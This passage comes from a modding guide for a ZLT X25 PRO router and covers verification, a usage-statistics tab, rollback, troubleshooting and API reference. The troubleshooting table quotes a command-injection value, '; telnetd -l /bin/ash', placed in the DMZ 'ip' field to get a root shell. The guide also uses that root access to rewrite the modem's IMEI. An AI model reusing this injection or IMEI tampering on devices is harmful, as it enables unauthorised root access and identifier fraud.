refused); `curl http://192.168.1.1/` should still be 200. After these steps the
`TZ_ENABLE_DMZ` value should be empty/`no` and the injected value should be
gone. (On our unit `mdlcfg -e | grep -i dmz` showed `TZ_ENABLE_DMZ=""` after the
API disable, and the nat `iptables -t nat -S | grep telnet` was empty.)

> If you reboot without this cleanup and `TZ_ENABLE_DMZ=yes` persists, the
> invalid/injected DMZ setting remains in flash. Always disable it explicitly.

---

## 8. Verification checklist

After the cleanup, `reboot` the router (from root shell or the UI). Wait
~45–60 s. Then:

```sh
curl -s http://192.168.1.1/copyright
# {"copyright":"2002-2027"}

curl -s -o /dev/null -w '%{http_code}\n' http://192.168.1.1/html/advance/imeiTool.html
# 200

curl -s http://192.168.1.1/js/advance/advancedConfig.js | grep -o 'IMEI Tool'
# IMEI Tool
```

Also verify the Router Usage files:

```sh
curl -s -o /dev/null -w '%{http_code}\n' http://192.168.1.1/html/advance/routerUsage.html
# 200

curl -s http://192.168.1.1/js/advance/advancedConfig.js | grep -o 'Router Usage'
# Router Usage
```

From the API (no login needed for these two):

```json
{"cmd":43,"method":"GET","sessionId":"","language":"en"}   -> "config_version":"X25PRO Unlocked"
{"cmd":133,"method":"GET","sessionId":"","language":"en"}  -> "module_imei":"<your IMEI>"
```

Then in a browser: log in at `http://192.168.1.1/index.html`, open
**Device Settings → Advanced Settings** → tabs should include **IMEI Tool**.
The tab should auto-read the current IMEI; **Read IMEI** repeats the read.
The normal Device Settings → Device Information page must show the same IMEI
(`cmd 133` `module_imei`). If you write a new value, both update immediately.

After a reboot the same must still be true (we verified: config version
`X25PRO Unlocked`, module_imei persisted, tab returned, port 23 closed).

---

## Router Usage tab (read-only, installed by the same installer)

![Router Usage tab](ui/router_usage_preview.png)

![Router Usage — Today hour view](ui/router_usage_today_preview.png)

The installer adds a second tab, **Router Usage**, to Device Settings →
Advanced Settings. It does not modify flow counters and needs no root at page
view time.

Files:

- `/tzwww/cgi-bin/router_usage.cgi` — validates the web session (cmd 207) and
  returns base64 of `/data/local/run/sys_dl_statistical_flow` and
  `sys_ul_statistical_flow`, plus the router's date.
- `/tzwww/html/advance/routerUsage.html` — the tab. The four cards are clickable: Today → hourly, This week → days, This month → days, This year → months. ECharts redraws the matching axis (GB vs Hours/Days/Months).
- `/tzwww/js/advance/routerUsage.js` — decodes the flow arrays and computes
  Today / This week / This month / This year.
- `advancedConfig.js` gets one more entry:
  `{title:"Router Usage",url:"html/advance/routerUsage.html"}`.

The flow file is 1208 bytes: an 8-byte little-endian header (`year`, `month`)
followed by 150 doubles in MB. On the verified 3.5.15 unit the values are
1-based monthly totals at index `1..12` (index 11 = previous month, index 12 =
current month), previous-month daily values at index `13..43` and current-month
daily values at `44..74`. The page adds the dl + ul files for the total.
The router keeps daily detail for the previous and current month only; the
yearly figure is the sum of its stored monthly totals. Data does not depend on
any Mac app — the router is counting 24/7.

### Hourly data (Today chart)

The router does not expose an hourly flow series to the admin account (the
built-in Traffic Statistics API returns `LIMITED_ACCESS`), so the installer
configures the already-present `vnstat` package for the WAN interface:

- WAN interface is detected from the default route (`ccmni2` on the tested unit).
- `vnstat.conf`: `DatabaseDir "/data/local/vnstat"`, `Interface "<WAN>"`;
  `/etc/config/vnstat` gets the WAN interface added.
- `/data/local/imei_ui/vnstat_update.sh` is a small loop started by `boot.sh`
  that runs `/usr/bin/vnstat -u -i <WAN>` every 60 s. It is needed because the
  stock `vnstatd` in this firmware does not keep saving after its first sample.
- `boot.sh` restores the two vnstat config files from
  `/data/local/imei_ui/root/etc/` before OpenWrt's S99vnstat starts.

**Hourly history starts when that collector is installed** (on the tested unit:
13:43 on 17 Dec 2026). Earlier hours of that first day have no data — the chart
labels those bars blank and says so. From then on the Today view shows 24 hour
buckets. vnstat 1.18 JSON values are KiB (multiplied by 1024 to get bytes).


All of this is in the same persistence tree (`/data/local/imei_ui/root/tzwww`,
`boot.sh`, rebuilt `/data/local/imei_ui/sysupgrade.tgz` and `/data/sysupgrade.tgz`).
To update a router that already had the IMEI Tool installed, simply re-run the
installer from a root shell, then do the normal cleanup/reboot.

---

## 9. Rollback

All from the root shell (you can re-obtain it with §4.3):

```sh
# stop using our added UI
rm -f /tzwww/html/advance/imeiTool.html /tzwww/js/advance/imeiTool.js
rm -f /tzwww/cgi-bin/router_usage.cgi /tzwww/html/advance/routerUsage.html /tzwww/js/advance/routerUsage.js
rm -rf /data/local/imei_ui/root/tzwww/cgi-bin/router_usage.cgi /data/local/imei_ui/root/tzwww/html/advance/routerUsage.html /data/local/imei_ui/root/tzwww/js/advance/routerUsage.js
cp /rom/tzwww/js/advance/advancedConfig.js /tzwww/js/advance/advancedConfig.js
cp /rom/tzwww/js/advance/advancedConfig.js /data/local/imei_ui/root/tzwww/js/advance/advancedConfig.js

# restore the stock copyright and config-version text if changed
cp /rom/tzwww/copyright /tzwww/copyright
mdlcfg -a SYS_CFG_VER='X25PRO Unlocked By Paragon®'; mdlcfg -c

# restore the IMEI (if you changed it):
#   /data/local/imei_ui/imei.orig is the pre-change 15 digits + newline
cp /data/local/imei_ui/imei.orig /productinfo/imei
mipc_wan_cli --at_cmd_old 'AT+EGMR=1,7,"<original IMEI>"'
sed -i 's/^module_imei:.*/module_imei:<original IMEI>/' /tmp/.devinfo_module_data
sync
reboot

# remove persistence, so the next boot comes from stock:
rm -rf /data/local/imei_ui
rm -f /data/sysupgrade.tgz
```

Note: undo the persistence *before* rebooting. If you delete `/data/local/imei_ui`
but leave `/data/sysupgrade.tgz`, the next boot's `1restore` will try to extract
it and `rc.local` will try to execute a missing `boot.sh` (harmless because of
`[ -x ]` guard, but remove the tar too).
After reboot the boot-time overlay is rebuilt from `/rom` and the added files
are gone. If you need immediate rollback without reboot, also remove the
files under `/tzwww` (listed above).

---

## 10. Troubleshooting / hard-won gotchas

| Symptom | Cause / fix |
|---|---|
| `NO_AUTH` on a command after a successful login | You are using the sessionId you sent in LOGIN, but the server returned a **different** `sessionId`; use that. Or session expired → call cmd 232/100 again. For POST also send the cmd 233 `token`. |
| Fake `sessionId` accepted as logged in | You checked `INIT_PAGE.account_level` — it's global. Use `cmd 207` (success only for a live session). Our CGI does this. |
| CGI returns `not logged in` even though the UI is logged in | `sessionStorage.sessionId` is per-tab. The tab must be opened from the same tab, not by typing `/html/...` in a new tab. Our tab is loaded via SPA `GET_HTML`, so it's fine. Also the admin session must not be expired; after our test logins log in again. |
| CGI session check always fails | The CGI uses http://192.168.1.1/cgi-bin/http.cgi. A request to http://127.0.0.1/... returns HTTP 200 with an EMPTY body on this firmware — don't use it. |
| `AT+EGMR` returned OK, `AT+CGSN` shows new, but Device Info still old | `/tmp/.devinfo_module_data`'s `module_imei:` line is the cached source for cmd 133. Update the line (our CGI does) or reboot. |
| After reboot the IMEI is old again | You didn't update `/productinfo/imei` (the boot-time source) after `AT+EGMR`. Write the same 15 digits + newline to `/productinfo/imei` and `sync`. |
| UI tab/appearance disappears after reboot | `/tzwww` is on a tmpfs overlay; do Phase C (persistent `/data/local/imei_ui` + `/data/sysupgrade.tgz` + rc.local hook + boot.sh re-arm). |
| `base64: not found` | BusyBox 1.30 has no base64 applet. Use `/usr/bin/openssl base64 -d -in INPUT -out OUTPUT` but **do not pass `-A`** — with this OpenSSL 1.1.1k build, `-A` produced a 0-byte result; without -A it decoded correctly. |
| `grep -R` gives nothing | BusyBox grep supports `-r`, not `-R` (the latter errors to stderr, which was hidden by `2>/dev/null`). Use `grep -r` or `grep -a`. |
| `nc: not found` on the router | BusyBox lacks nc. Use host tools or Python sockets. telnetd is the only listening service we start. |
| login attempts exhausted / login_times low | Don't guess passwords. A successful admin login works; the runtime failure state is in `/tmp/login_fail_*` (clear it via root if needed). Our failed tests set login_times=1; successful login still worked; after reboot `/tmp` is cleared. |
| `dmz` field is not cleared | API disable with `ip:""` does not clear TZ_DMZ_DEST_IP. You must also run `mdlcfg -a TZ_DMZ_DEST_IP=` in the root shell. |
| `/24` default gateway is not 192.168.1.1 | The injection string contains the target IP inside the `ip` field; adjust the text before `; telnetd -l /bin/ash` only, then call cmd 172. Keep the command exact otherwise. |
| after changing SYS_CFG_VER, old text returns after reboot | Call `mdlcfg -c` after `mdlcfg -a SYS_CFG_VER=...`. |

---

## Appendix A — API commands and facts (quick reference)

All bodies POST to `/cgi-bin/http.cgi` with `Content-Type: application/json`.
Always include the returned session in `sessionId`; include `token` for
`method:"POST"` commands.

| cmd | meaning | notes |
|---|---|---|
| 232 | GET_NEXT_LOGIN_TIME | returns `token` used in login password hash |
| 100 | LOGIN | `username`, `passwd=sha256(token+password)`, `subcmd:0`, `isAutoUpgrade:"0"` → returns NEW `sessionId`, `user_level`, `AUTH` |
| 233 | RESET_LOGIN_TIME | GET; returns POST `token` |
| 80 | INIT_PAGE | pre/post login; `account_level` is global — not a session check |
| 43 | DEVICE_VERSION_INFO | `config_version` (SYS_CFG_VER), firmware fields |
| 133 | ROUTER_INFO | `module_imei` (from the devinfo cache) — works unauthenticated |
| 207 | DEVICE_INFO | **session-bound** auth probe: valid session → success; fake → NO_AUTH |
| 172 | NETWORK_SERVICE | subcmd 6 = DMZ. Injection payload in `ip` as in §4.3 |
| 101 | LOGOUT | POST with token; invalidates the session |
| 6 | SYS_REBOOT | UI uses rebootType etc.; a root-shell `reboot` is simpler |

Useful files consumed by this procedure:

- `/productinfo/imei` — 15 digits + `\n`; source for boot restore
- `/tmp/.devinfo_module_data` — line `module_imei:<15 digits>` (cmd 133 cache)
- `/mnt/data/etc/tzcfg/main_config` — accounts (`SYS_*_LOGIN_*`) exported config
- `/tmp/mdlcfg.sysconfig` — includes `SYS_CFG_VER`
- `/etc/init.d/1restore`, `/etc/init.d/done`, `/etc/rc.local`
- `/etc/init.d/telnetd` (starts only when `SYS_TELNET_SWITCH=1`; port 4719 with login.sh — not used here)
- `/data/local/imei_ui/` — this procedure's persistent store
- `/data/sysupgrade.tgz` — boot restore tar (deleted after extraction; re-armed by boot.sh)

## Appendix B — what the successful test looked like

- `curl /copyright` → `{"copyright":"2002-2027"}`
- `cmd43.config_version` → `X25PRO Unlocked`
- `cmd133.module_imei` → `<new-imei-redacted>` (the changed value)
- after reboot: same values; `/tzwww/html/advance/imeiTool.html` → 200;
  `advancedConfig.js` contains `IMEI Tool`; port 23 → connection refused.
- `AT+CGSN` → `<new-imei-redacted>`; `/productinfo/imei` → `<new-imei-redacted>`;
  `.devinfo_module_data` line → `module_imei:<new-imei-redacted>`.
- We changed the IMEI from `<old-imei-redacted>` → `<new-imei-redacted>` in testing.
  The tool's write path was: old value → write → `cmd133` immediately old;
  new value → write → `cmd133` immediately new; reboot → new persists.
  This proves both cache layers are updated correctly.

## Appendix C — files in this folder

- `ui/imei_tool.cgi` — CGI source (identical to the code in §5.2; md5 `e0b8f96b...`)
- `ui/advance_imeiTool.html` — tab HTML (§5.3; md5 `25fa1a52...`)
- `ui/advance_imeiTool.js` — tab JS (§5.4; md5 `4cf091d5...`)
- `ui/live_advancedConfig.js` — patched advancedConfig.js (md5 `ccbb8ee8...`)
- `ui/router_usage.cgi` — Router Usage CGI (md5 `694ff031...`)
- `ui/advance_routerUsage.html` — Router Usage page HTML (md5 `0609733f...`)
- `ui/advance_routerUsage.js` — Router Usage page JS (md5 `17f62d6c...`)
- `ui/vnstat.conf`, `ui/vnstat.config`, `ui/vnstat_update.sh` — WAN hourly collector reference files
- `REPORT.md` — discovery notes, screenshots/reference, earlier analysis.

## References — community prior art

These external community projects were consulted while researching ZLT/MediaTek
routers. **All are ZLT X28 projects, not X25 PRO** — do not flash their
firmware/images onto an X25 PRO. They informed the approach and comparison only.

- [Mr-Tezar/ZLT-X28-Firmware-Update-File-1.5.13-simLock](https://github.com/Mr-Tezar/ZLT-X28-Firmware-Update-File-1.5.13-simLock) — ZLT-X28 firmware 1.5.13 + SIM-lock/unlock guide.
- [Mr-Tezar/ZLT-Modem-Unlock-Tool](https://github.com/Mr-Tezar/ZLT-Modem-Unlock-Tool) — ZLT-X28 automatic unlock and management tool.
- [Mr-Tezar/Modem-Flash-Tool-v6](https://github.com/Mr-Tezar/Modem-Flash-Tool-v6) — MediaTek modem flash tool.
- [Mr-Tezar/Tozed-ZLT-Firmware-Dump](https://github.com/Mr-Tezar/Tozed-ZLT-Firmware-Dump) — Tozed ZLT firmware dumps (RG500L-EU AP/AC).
- [safuapy/zlt-x28-unbrick](https://github.com/safuapy/zlt-x28-unbrick) — recovery toolkit for bricked/locked ZLT-X28 (MediaTek MT6890 NAND; mtkclient patches, DA loader, stock images).
- [safuapy/zlt-x28-openwrt2305](https://github.com/safuapy/zlt-x28-openwrt2305) — OpenWrt 23.05 userspace on the ZLT X28 (vendor 4.19 kernel).

See also [`REFERENCES.md`](REFERENCES.md).
